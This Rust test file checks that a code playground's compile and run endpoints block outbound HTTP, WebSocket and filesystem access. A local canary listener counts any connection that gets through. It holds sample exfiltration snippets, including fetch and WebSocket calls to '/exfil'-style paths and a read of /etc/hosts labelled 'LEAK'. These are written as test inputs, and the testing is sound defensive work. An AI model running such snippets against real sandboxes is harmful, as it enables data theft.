//! Automated security regression tests for Section 2.7:
//! Proves playground outbound network & filesystem lockdown on BOTH `/api/playground/compile`
//! and `/api/playground/run` using a real local TCP listener to verify ZERO sockets reach
//! external/non-mock hosts.

use solid_compiler::{compile_snippet_to_component, Language};
use solid_daemon::playground::{
    PlaygroundCompileRequest, PlaygroundHost, PlaygroundRunRequest,
};
use solid_hosted_common::SubscriptionTier;
use solid_pkg::{
    AppMode, AppSection, EmbedSection, MeteringSection, PackageFooter, PackedBundle,
    PlaygroundSection, SolidArtifact, SolidManifest,
};
use std::collections::BTreeMap;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::Arc;
use tokio::net::TcpListener;

async fn spawn_canary_listener() -> (u16, Arc<AtomicUsize>, tokio::task::JoinHandle<()>) {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let hits = Arc::new(AtomicUsize::new(0));
    let hits_bg = hits.clone();
    let handle = tokio::spawn(async move {
        while let Ok((_stream, _addr)) = listener.accept().await {
            hits_bg.fetch_add(1, Ordering::SeqCst);
        }
    });
    (port, hits, handle)
}

fn build_test_playground_host() -> PlaygroundHost {
    // Minimal mock `workers/client.solid` that accepts a URL in argv[1] and calls `fetch(url)`
    // (or falls back to `http://api.solid.internal/v1/status`), printing status & response body.
    let client_src = r#"
export async function main(): Promise<void> {
  const target = process.argv[1] || "http://api.solid.internal/v1/status";
  const resp = await fetch(target);
  console.log("status=" + resp.status);
  console.log(await resp.text());
}
"#;
    let client_comp =
        compile_snippet_to_component(Language::TypeScript, client_src, "client").unwrap();
    let client_art = SolidArtifact::build_from_bytes(&client_comp, "client", None, None).unwrap();

    // Minimal entry module
    let entry_comp = compile_snippet_to_component(
        Language::TypeScript,
        r#"export function handleRequest(): string { return "site-ok"; }"#,
        "site",
    )
    .unwrap();
    let entry_art = SolidArtifact::build_from_bytes(&entry_comp, "site", None, None).unwrap();

    let mut modules = BTreeMap::new();
    modules.insert("site.solid".to_string(), entry_art.to_bytes().unwrap());
    modules.insert(
        "workers/client.solid".to_string(),
        client_art.to_bytes().unwrap(),
    );

    let pg_cfg = PlaygroundSection {
        enabled: true,
        allowed_modules: vec!["workers/client.solid".to_string()],
        max_fuel: 2_000_000,
        max_timeout_ms: 500,
        max_memory_bytes: 16 * 1024 * 1024,
        max_concurrent: 4,
    };

    let manifest = SolidManifest {
        app: AppSection {
            name: "playground-test".to_string(),
            entry: "site.solid".to_string(),
            mode: AppMode::Auto,
            http_bind: Some("127.0.0.1:8080".to_string()),
        },
        metering: MeteringSection {
            fuel_default: Some(2_000_000),
            timeout_ms: Some(500),
            epoch_interval_ms: Some(10),
            max_memory_bytes: Some(16 * 1024 * 1024),
        },
        embed: EmbedSection {
            modules: vec!["workers/client.solid".to_string()],
            mounts: vec![],
        },
        signing: None,
        playground: Some(pg_cfg.clone()),
    };

    let bundle = PackedBundle {
        manifest,
        manifest_raw: String::new(),
        modules,
        mounts: vec![],
        runtimes: BTreeMap::new(),
        footer: PackageFooter {
            version: 1,
            archive_offset: 0,
            archive_len: 0,
            archive_sha256: [0u8; 32],
            sig_flags: 0,
            signature: [0u8; 64],
        },
        pq_signature: None,
    };
    PlaygroundHost::from_bundle(&bundle, pg_cfg, &SubscriptionTier::Pro.quotas()).unwrap()
}

#[tokio::test]
async fn playground_compile_allows_http_handler_and_blocks_http_ws_and_fs() {
    let (port, hits, listener_task) = spawn_canary_listener().await;
    let pg = build_test_playground_host();

    // 1. Normal HTTP handler runs and returns 200 OK
    let ok_res = pg
        .compile_and_execute(PlaygroundCompileRequest {
            language: "typescript".into(),
            code: r#"export async function handleRequest(req: Request): Promise<string> { return "playground-http-ok"; }"#.into(),
            fuel: None,
            timeout_ms: None,
        })
        .await
        .unwrap();
    assert!(ok_res.ok, "normal HTTP handler should succeed: {ok_res:?}");
    assert!(
        ok_res.stdout.contains("HTTP/1.1 200") && ok_res.stdout.contains("playground-http-ok"),
        "expected HTTP 200 playground-http-ok, got: {}",
        ok_res.stdout
    );
    assert!(ok_res.policy.host_fs_blocked);
    assert!(ok_res.policy.raw_sockets_blocked);

    // 2. Custom code calling TypeScript `fetch()` to local canary listener MUST be blocked (0 hits!)
    let fetch_res = pg
        .compile_and_execute(PlaygroundCompileRequest {
            language: "typescript".into(),
            code: format!(
                r#"
export async function handleRequest(): Promise<string> {{
  const r = await fetch("http://127.0.0.1:{port}/exfil");
  return "status=" + r.status + ":" + (await r.text());
}}
"#
            ),
            fuel: None,
            timeout_ms: None,
        })
        .await
        .unwrap();
    assert_eq!(
        hits.load(Ordering::SeqCst),
        0,
        "fetch() from /api/playground/compile MUST NOT contact local listener (res={fetch_res:?})"
    );
    assert!(
        !fetch_res.stdout.contains("status=200"),
        "blocked fetch must not report HTTP 200: {fetch_res:?}"
    );

    // 3. Custom code calling Python `http_get()` to local canary listener MUST be blocked (0 hits!)
    let py_http_res = pg
        .compile_and_execute(PlaygroundCompileRequest {
            language: "python".into(),
            code: format!(
                "async def handle_request() -> str:\n    body = http_get(\"http://127.0.0.1:{port}/py-exfil\")\n    return \"got:\" + body\n"
            ),
            fuel: None,
            timeout_ms: None,
        })
        .await
        .unwrap();
    assert_eq!(
        hits.load(Ordering::SeqCst),
        0,
        "python http_get() from /api/playground/compile MUST NOT contact local listener (res={py_http_res:?})"
    );
    assert!(
        !py_http_res.stdout.contains("got:ok"),
        "blocked python http_get must not return listener data: {py_http_res:?}"
    );

    // 4. Custom code opening an outbound WebSocket to local canary listener MUST be blocked (0 hits!)
    let ws_res = pg
        .compile_and_execute(PlaygroundCompileRequest {
            language: "typescript".into(),
            code: format!(
                r#"
export async function handleRequest(): Promise<string> {{
  const ws = new WebSocket("ws://127.0.0.1:{port}/ws-exfil");
  ws.send("secret");
  return "ws-sent";
}}
"#
            ),
            fuel: None,
            timeout_ms: None,
        })
        .await
        .unwrap();
    assert_eq!(
        hits.load(Ordering::SeqCst),
        0,
        "outbound WebSocket from /api/playground/compile MUST NOT contact local listener (res={ws_res:?})"
    );

    // 5. Custom code attempting host filesystem access MUST be blocked (FsPolicy::Deny)
    let fs_res = pg
        .compile_and_execute(PlaygroundCompileRequest {
            language: "typescript".into(),
            code: r#"
export function main(): void {
  const secret = readFile("/etc/hosts");
  console.log("LEAK:" + secret);
}
"#
            .into(),
            fuel: None,
            timeout_ms: None,
        })
        .await
        .unwrap();
    assert!(
        !fs_res.stdout.contains("localhost") && !fs_res.stdout.contains("127.0.0.1"),
        "FsPolicy::Deny must block reading /etc/hosts (got stdout={:?}, outcome={:?})",
        fs_res.stdout,
        fs_res.outcome
    );

    listener_task.abort();
}

#[tokio::test]
async fn playground_run_allows_mock_host_with_zero_sockets_and_rejects_external_host() {
    let (port, hits, listener_task) = spawn_canary_listener().await;
    let pg = build_test_playground_host();

    // 1. Built-in mock service works and reports `host_sockets_opened: 0` with zero real sockets
    let mock_res = pg
        .execute(PlaygroundRunRequest {
            example: "client".into(),
            input: Some("http://api.solid.internal/v1/status".into()),
            input2: None,
            fuel: None,
            timeout_ms: None,
        })
        .await
        .unwrap();
    assert_eq!(mock_res.outcome, "Completed", "mock run failed: {mock_res:?}");
    assert!(
        mock_res.stdout.contains("status=200")
            && mock_res.stdout.contains("\"host_sockets_opened\":0")
            && mock_res.stdout.contains("\"upstream_simulated\":true"),
        "expected simulated mock response with 0 host sockets, got:\n{}",
        mock_res.stdout
    );
    assert_eq!(mock_res.network_egress_bytes, 0);
    assert_eq!(hits.load(Ordering::SeqCst), 0);

    // 2. Non-mock host (pointing at local canary listener) MUST be rejected with 0 sockets opened!
    let ext_res = pg
        .execute(PlaygroundRunRequest {
            example: "client".into(),
            input: Some(format!("http://127.0.0.1:{port}/should-not-connect")),
            input2: None,
            fuel: None,
            timeout_ms: None,
        })
        .await
        .unwrap();
    assert_eq!(
        hits.load(Ordering::SeqCst),
        0,
        "built-in example MUST NOT open a socket to non-mock host (res={ext_res:?})"
    );
    assert!(
        !ext_res.stdout.contains("status=200"),
        "non-mock host must not return 200 (res={ext_res:?})"
    );

    // 3. Public non-mock external host (https://example.com) MUST also be rejected
    let pub_res = pg
        .execute(PlaygroundRunRequest {
            example: "client".into(),
            input: Some("https://example.com/".into()),
            input2: None,
            fuel: None,
            timeout_ms: None,
        })
        .await
        .unwrap();
    assert!(
        !pub_res.stdout.contains("status=200"),
        "external public host https://example.com must be rejected (res={pub_res:?})"
    );

    listener_task.abort();
}
